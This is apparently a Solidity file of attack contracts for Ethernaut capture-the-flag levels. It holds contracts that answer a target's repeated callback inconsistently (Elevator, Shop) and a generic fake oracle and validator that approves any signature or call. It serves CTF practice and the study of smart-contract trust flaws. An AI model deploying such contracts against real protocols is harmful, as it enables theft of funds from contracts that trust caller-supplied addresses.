// SPDX-License-Identifier: MIT
// The target asks YOUR contract a question twice (Ethernaut Elevator, Shop) or trusts a token/oracle address you supply.
// NOT compiled on the machine that wrote it (no solc there): run `forge build` once before a CTF.
pragma solidity ^0.8.20;

interface IElevator {
    function goTo(uint256 floor) external;
}

// Elevator: isLastFloor is called twice; answer false, then true.
contract TwoFacedBuilding {
    bool private called;

    function isLastFloor(uint256) external returns (bool) {
        bool r = called;
        called = true;
        return r;
    }

    function pwn(address t) external {
        IElevator(t).goTo(1);
    }
}

interface IShop {
    function buy() external;
    function isSold() external view returns (bool);
}

// Shop: price() is `view` (no storage write allowed) -> derive the answer from state the TARGET changes between calls.
contract TwoFacedBuyer {
    function price() external view returns (uint256) {
        return IShop(msg.sender).isSold() ? 0 : 100;
    }

    function pwn(address t) external {
        IShop(t).buy();
    }
}

// Fake oracle / registry / validator: answer whatever unlocks the path.
contract YesMan {
    uint256 public price = 1;

    function setPrice(uint256 p) external {
        price = p;
    }

    function isValidSignature(bytes32, bytes calldata) external pure returns (bytes4) {
        return 0x1626ba7e;                        // ERC-1271 magic value
    }

    fallback() external payable {
        assembly {
            mstore(0, 1)
            return(0, 32)                          // any unknown function returns `true` / 1
        }
    }
}
